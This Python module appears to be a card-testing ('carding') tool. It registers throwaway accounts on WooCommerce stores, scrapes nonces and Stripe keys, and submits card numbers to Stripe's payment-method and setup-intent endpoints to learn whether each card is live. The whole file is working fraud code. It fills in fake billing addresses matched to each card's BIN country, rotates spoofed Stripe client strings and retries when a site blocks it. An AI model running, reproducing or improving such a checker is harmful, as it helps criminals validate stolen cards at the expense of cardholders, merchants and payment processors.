"""AUTH -> $0.00 — always on the bare connection, never through a proxy.

Setup intent is created at wp_ajax_...wc_stripe_create_and_confirm_setup_intent
(admin-ajax.php), which creates the customer server-side. The Woo form is then
posted with `wc-stripe-setup-intent` so the token attaches to the account.
"""
import asyncio, json, random, re, time, uuid
from urllib.parse import urlparse

from .net import (ProxyPool, Transport, CardSession, RouteError, RouteExhausted,
                  NoRouteAvailable, generate_email, normalize_site, parse_card)

MAU_SITES = ["beeyoupr.com"]

BLOCK_MARKERS = ("blocked your IP", "Access Denied", "Attention Required", "Just a moment")
LOGGED_IN = ("customer-logout", "woocommerce-MyAccount-navigation", "/my-account/orders")
DEFAULT_PK = "pk_live_NSwKW7ski5caW72mgC8o3Wgc00FuEKWUov"
DEFAULT_JSV = "6902af745"
SITE_RETRIES = 3
JITTER = (0.10, 0.25)
PROFILE_TTL = 300
PM_URL = "https://api.stripe.com/v1/payment_methods"

TRANSIENT_CODES = {"processing_error", "rate_limit", "api_error",
                   "api_connection_error", "try_again_later", "lock_timeout"}

UA_VARIANTS = {
    "stripe": ["stripe.js/{v}; stripe-js-v3/{v}; payment-element; deferred-intent",
               "stripe.js/{v}; stripe-js-v3; payment-element; deferred-intent",
               "stripe.js/{v}; stripe-js-v3; payment-element"],
    "wcpay": ["stripe.js/{v}; stripe-js-v3/{v}; woocommerce-payments; deferred-intent",
              "stripe.js/{v}; stripe-js-v3; woocommerce-payments",
              "stripe.js/{v}; stripe-js-v3; payment-element"],
}

NONCE_NAME_RE = re.compile(r'name="([^"]*nonce[^"]*)"\s+value="([^"]+)"', re.I)
NONCE_JSON_RE = re.compile(r'"([A-Za-z0-9_]*(?:nonce|Nonce)[A-Za-z0-9_]*)"\s*:\s*"([^"]+)"')
KEY_RE = re.compile(r'pk_(?:live|test)_[A-Za-z0-9]{20,}')
JSV_RE = re.compile(r'(?:stripe-js-v3|js\.stripe\.com/v3)/([a-z0-9]{6,})', re.I)
MSG_RE = re.compile(r'class="woocommerce-message"[^>]*>(.*?)</', re.S)
ERR_RE = re.compile(r'class="woocommerce-error"[^>]*>(.*?)</', re.S)

_PROFILE = {}
_BIN = {}

BIN_URLS = ("https://lookup.binlist.net/{b}", "https://data.handyapi.com/bin/{b}")

ADDR = {
    "US": [("10080", "New York", "NY", "350 5th Ave"),
           ("90210", "Beverly Hills", "CA", "9601 Wilshire Blvd"),
           ("60601", "Chicago", "IL", "233 S Wacker Dr"),
           ("33101", "Miami", "FL", "200 S Biscayne Blvd"),
           ("75001", "Dallas", "TX", "1717 Main St")],
    "GB": [("SW1A 1AA", "London", "", "10 Downing St"),
           ("M1 1AE", "Manchester", "", "1 Piccadilly"),
           ("B1 1AA", "Birmingham", "", "1 New St")],
    "CA": [("M5V 2T6", "Toronto", "ON", "290 Bremner Blvd"),
           ("V6B 1A1", "Vancouver", "BC", "800 Robson St")],
    "AU": [("2000", "Sydney", "NSW", "1 Macquarie St"),
           ("3000", "Melbourne", "VIC", "1 Collins St")],
}


class SiteError(Exception):
    pass


def nonce_map(html):
    found = {}
    for k, v in NONCE_NAME_RE.findall(html):
        found.setdefault(k.lower(), v)
    for k, v in NONCE_JSON_RE.findall(html):
        found.setdefault(k.lower(), v)
    return found


def pick_nonce(found, *needles):
    for needle in needles:
        for k, v in found.items():
            if needle in k:
                return v
    return None


def base_of(site):
    """Accept store.com, /my-account/, /payment-methods/, /add-payment-method(s)/."""
    raw = (site or "").strip()
    if not raw:
        return ""
    if not raw.startswith(("http://", "https://")):
        raw = "https://" + raw
    u = urlparse(raw)
    if not u.netloc:
        return ""
    return f"{u.scheme}://{u.netloc}/my-account/"


def profile_of(dom):
    p = _PROFILE.get(dom)
    if p and time.time() - p.get("ts", 0) <= PROFILE_TTL:
        return p
    return {}


def remember(dom, **kw):
    p = profile_of(dom)
    p.update(kw)
    p["ts"] = time.time()
    _PROFILE[dom] = p


def classify_error(err):
    if not isinstance(err, dict):
        return "DECLINED", "card rejected"
    msg = err.get("message") or err.get("decline_code") or "card rejected"
    if err.get("code") in TRANSIENT_CODES:
        return None, msg
    return "DECLINED", msg


def html_outcome(html):
    if not html:
        return None
    if MSG_RE.search(html) or "payment method added" in html.lower():
        return "APPROVED", "payment method added"
    e = ERR_RE.search(html)
    if e:
        msg = re.sub(r"<[^>]+>", "", e.group(1)).strip()[:140]
        return "DECLINED", msg or "declined"
    return None


def random_address(cc):
    table = ADDR.get(cc) or ADDR["US"]
    postal, city, state, line1 = random.choice(table)
    return {"postal": postal, "city": city, "state": state, "line1": line1}


async def bin_country(cs, num):
    b = (num or "")[:8]
    if len(b) < 6:
        return "US"
    if b in _BIN:
        return _BIN[b]
    for tpl in BIN_URLS:
        try:
            r = await cs.request("GET", tpl.format(b=b),
                                 headers={"accept": "application/json"})
            if r.status != 200:
                continue
            j = r.json()
            cc = ((j.get("country") or {}).get("alpha2")
                  if "country" in j else j.get("Country", {}).get("A2"))
            if isinstance(cc, str) and len(cc) == 2:
                _BIN[b] = cc.upper()
                return _BIN[b]
        except Exception:
            continue
    _BIN[b] = "US"
    return "US"


def _read(txt, status=200):
    txt = (txt or "").strip()
    if not txt:
        raise SiteError(f"handler empty ({status})")
    if not txt.startswith(("{", "[")):
        got = html_outcome(txt)
        if got:
            return got
        raise SiteError(f"handler html ({status}): {txt[:100]}")
    try:
        js = json.loads(txt)
    except Exception:
        raise SiteError(f"handler non-JSON ({status}): {txt[:100]}")
    if js.get("success"):
        st = (js.get("data") or {}).get("status")
        if st == "requires_action":
            return "3DS", "requires_action"
        return "APPROVED", "payment method added"
    st, msg = classify_error((js.get("data") or {}).get("error"))
    return (st or "DECLINED"), msg


async def _create_pm(cs, dom, key, gw, card, prof, email):
    """-> (pm_id, status, message). pm_id None means the card was settled."""
    jsv = prof.get("jsv") or DEFAULT_JSV
    order = []
    if prof.get("ua") is not None:
        order.append(prof["ua"])
    for tpl in UA_VARIANTS[gw]:
        u = tpl.format(v=jsv)
        if u not in order:
            order.append(u)

    country = await bin_country(cs, card["number"])
    hdr = {"accept": "application/json",
           "content-type": "application/x-www-form-urlencoded",
           "origin": "https://js.stripe.com",
           "referer": "https://js.stripe.com/"}
    last = "surface rejected"

    for ua in order:
        addr = random_address(country)
        data = {"type": "card", "card[number]": card["number"],
                "card[cvc]": card["cvc"], "card[exp_month]": card["mm"],
                "card[exp_year]": card["yy"],
                "billing_details[email]": email,
                "billing_details[address][country]": country,
                "billing_details[address][postal_code]": addr["postal"],
                "billing_details[address][line1]": addr["line1"],
                "billing_details[address][city]": addr["city"],
                "billing_details[address][state]": addr["state"],
                "allow_redisplay": "unspecified",
                "referrer": dom, "key": key,
                "guid": str(uuid.uuid4()), "muid": str(uuid.uuid4()),
                "sid": str(uuid.uuid4())}
        if ua:
            data["payment_user_agent"] = ua

        r = await cs.request("POST", PM_URL, headers=hdr, data=data)
        try:
            j = r.json()
        except Exception:
            raise SiteError("stripe non-JSON")
        if isinstance(j, dict) and j.get("id"):
            remember(dom, ua=ua)
            return j["id"], None, ""
        err = (j or {}).get("error") or {}
        msg = err.get("message") or ""
        if "unsupported" in msg.lower() or "Invalid API Key" in msg:
            last = msg
            continue
        st, m = classify_error(err)
        if st is None:
            raise RouteError(m)
        return None, st, m

    raise SiteError(f"surface rejected ({gw}): {last[:110]}")


async def _flow(cs, base, card):
    dom = "{0.scheme}://{0.netloc}".format(urlparse(base))
    prof = profile_of(dom)

    r = await cs.request("GET", base, headers={"accept": "text/html,*/*;q=0.8"})
    page = r.text
    if r.status == 403 or any(m in page for m in BLOCK_MARKERS):
        raise RouteError(f"site blocked ({r.status})")

    nonce = pick_nonce(nonce_map(page), "register-nonce")
    if not nonce:
        raise SiteError("no register form on my-account")

    email = f"{uuid.uuid4().hex[:12]}@gmail.com"
    pw = f"Pass{random.randint(100000, 999999)}!"

    rr = await cs.request("POST", base,
                          data={"email": email, "account_password": pw,
                                "woocommerce-register-nonce": nonce,
                                "_wp_http_referer": "/my-account/", "register": "Register"},
                          headers={"content-type": "application/x-www-form-urlencoded",
                                   "referer": base, "origin": dom})
    rt = rr.text
    if not any(m in rt for m in LOGGED_IN):
        ln = pick_nonce(nonce_map(rt), "login-nonce")
        if not ln:
            raise SiteError("register rejected")
        lr = await cs.request("POST", base,
                              data={"username": email, "password": pw,
                                    "woocommerce-login-nonce": ln, "login": "Log in"},
                              headers={"content-type": "application/x-www-form-urlencoded",
                                       "referer": base})
        if not any(m in lr.text for m in LOGGED_IN):
            raise SiteError("auth failed")

    pay = f"{dom}/my-account/add-payment-method/"
    pr = await cs.request("GET", pay, headers={"referer": base})
    pt = pr.text
    if "add-payment-method" not in pr.url:
        raise SiteError("payment page redirected away")
    if "woocommerce-login-nonce" in pt:
        raise SiteError("session lost before payment page")

    nmap = nonce_map(pt)
    gw = "wcpay" if "wc-woocommerce_payments-new-payment-method" in pt else "stripe"
    pnonce = pick_nonce(nmap, "add-payment-method-nonce")
    if not pnonce:
        raise SiteError("no payment nonce")

    key = prof.get("key")
    if not key:
        m = KEY_RE.search(pt)
        key = m.group(0) if m else DEFAULT_PK
        remember(dom, key=key)
    jsv = JSV_RE.search(pt)
    if jsv and not prof.get("jsv"):
        remember(dom, jsv=jsv.group(1))

    pm_id, st, msg = await _create_pm(cs, dom, key, gw, card, prof, email)
    if pm_id is None:
        return st, msg

    hdr = {"accept": "application/json, text/javascript, */*; q=0.01",
           "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
           "origin": dom, "referer": pay, "x-requested-with": "XMLHttpRequest"}

    if gw == "wcpay":
        payload = {"payment_method": "woocommerce_payments",
                   "wc-woocommerce_payments-new-payment-method": pm_id,
                   "woocommerce-add-payment-method-nonce": pnonce,
                   "woocommerce_add_payment_method": "1",
                   "_wp_http_referer": "/my-account/add-payment-method/"}
        cr = await cs.request("POST", f"{dom}/?wc-ajax=add_payment_method",
                              data=payload, headers=hdr)
        return _read(cr.text, cr.status)

    cn = pick_nonce(nmap, "createandconfirmsetupintentnonce")
    if not cn:
        raise SiteError("no setup-intent nonce")

    cr = await cs.request(
        "POST",
        f"{dom}/wp-admin/admin-ajax.php?action=wc_stripe_create_and_confirm_setup_intent",
        data={"_ajax_nonce": cn,
              "wc-stripe-payment-method": pm_id,
              "wc-stripe-payment-type": "card"},
        headers=hdr)
    try:
        js = cr.json()
    except Exception:
        raise SiteError(f"intent non-JSON ({cr.status}): {cr.text[:90]}")

    if not js.get("success"):
        st, msg = classify_error((js.get("data") or {}).get("error"))
        if st is None:
            raise RouteError(msg)
        return st, msg

    d = js.get("data") or {}
    si = d.get("id")
    status = d.get("status")
    if status == "requires_action":
        return "3DS", "requires_action"

    if si:
        payload = {"payment_method": "stripe",
                   "wc-stripe-setup-intent": si,
                   "woocommerce-add-payment-method-nonce": pnonce,
                   "woocommerce_add_payment_method": "1",
                   "_wp_http_referer": "/my-account/add-payment-method/"}
        ar = await cs.request("POST", pay, data=payload,
                              headers={**hdr, "accept": "text/html,*/*;q=0.8"})
        got = html_outcome(ar.text)
        if got and got[0] == "APPROVED":
            return "APPROVED", "payment method added"

    return "APPROVED", f"setup intent {status or 'succeeded'}"


async def _on_site(tp, ladder, site, card):
    last = "site failed"
    for _ in range(SITE_RETRIES):
        try:
            async with CardSession(tp, ladder, "direct") as cs:
                await asyncio.sleep(random.uniform(*JITTER))
                st, msg = await _flow(cs, site, card)
                return {"status": st, "response": msg, "site": site, "proxy": "direct"}
        except RouteExhausted:
            return {"status": "ERROR", "response": "routes exhausted",
                    "site": site, "proxy": "direct"}
        except (RouteError, SiteError) as e:
            last = str(e)
        except asyncio.TimeoutError:
            last = "timeout"
    return {"status": "ERROR", "response": last, "site": site, "proxy": "direct"}


async def check(card_string: str, pool: ProxyPool, extra_sites=()):
    card = parse_card(card_string)
    if not card:
        return {"status": "ERROR", "response": "invalid card format"}

    ladder = pool.ladder("direct")

    custom = []
    for chunk in extra_sites:
        for piece in re.split(r"[,\n]", chunk or ""):
            t = base_of(piece.strip())
            if t:
                custom.append(t)

    random.shuffle(custom)
    sites = custom + [base_of(normalize_site(s)) for s in MAU_SITES]

    last = "no sites"
    async with Transport() as tp:
        for site in sites:
            res = await _on_site(tp, ladder, site, card)
            if res["status"] != "ERROR":
                return res
            last = res["response"]
    return {"status": "ERROR", "response": last}